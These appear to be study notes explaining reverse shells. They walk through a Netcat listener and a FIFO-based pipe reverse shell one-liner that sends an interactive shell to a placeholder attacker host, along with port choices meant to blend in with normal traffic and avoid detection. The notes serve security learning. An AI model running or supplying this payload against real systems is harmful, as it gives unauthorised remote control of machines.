# Reverse Shell

## Overview

In a reverse shell, the connection starts from the target system and goes to the attacker's machine. This can help avoid detection from network firewalls and other security appliances.

## Key Concepts

### The Listener

The attacker first starts a Netcat listener:

![Netcat listener on port 443](../../assets/Pasted%20image%2020260820230314.png)

*Figure: Netcat listener started with nc -lvnp 443, listening on 0.0.0.0 port 443.*

The Netcat options are:

- `-l` — Listen mode.
- `-v` — Verbose mode.
- `-n` — Prevents connections from using DNS for lookup.
- `-p` — Indicates the port.

Common ports are **53**, **80**, **8080**, **443**, **139**, and **445**. These help blend the reverse shell with legitimate traffic and avoid detection by security appliances.

### Gaining Reverse Shell Access

An example payload is a **pipe reverse shell**:

```bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc ATTACKER_IP ATTACKER_PORT >/tmp/f
```

- `rm -f /tmp/f` — Removes any existing named pipe file at `/tmp/f`. This ensures the script can create a new named pipe without conflicts.
- A **pipe file** (often called a **FIFO — First In, First Out**) is a special type of file in Linux/Unix. It lets two processes communicate with each other.
- `mkfifo /tmp/f` — Creates a named pipe, or FIFO, at `/tmp/f`. Named pipes allow two-way communication between processes. Here it acts as a conduit for input and output.
- `cat /tmp/f` — Reads data from the named pipe. It waits for input that can be sent through the pipe.
- `| sh -i 2>&1` — The output of `cat` is piped to an interactive shell. This allows the attacker to execute commands interactively. The `2>&1` redirects standard error to standard output, so error messages are sent back to the attacker.

Linux processes have three standard streams:

| Number | Name | Purpose |
| --- | --- | --- |
| 0 | stdin | Input |
| 1 | stdout | Normal output |
| 2 | stderr | Error output |

So `2>&1` sends error output to the same place as normal output.

- `| nc ATTACKER_IP ATTACKER_PORT >/tmp/f` — Pipes the shell's output through `nc` (Netcat) to the attacker's IP address (`ATTACKER_IP`) on the attacker's port (`ATTACKER_PORT`).
- `>/tmp/f` — Sends the output of the commands back into the named pipe. This allows bidirectional communication.

## Practical Steps / Commands

1. Start the listener on the attacker machine:

```bash
nc -lvnp 443
```

2. Run the pipe reverse shell payload on the target, with the attacker's IP and port.

## Key Takeaways

- In a reverse shell, the target connects out to the attacker.
- The listener must be running before the payload connects.
- Common ports such as 443 help the traffic blend in with legitimate traffic.
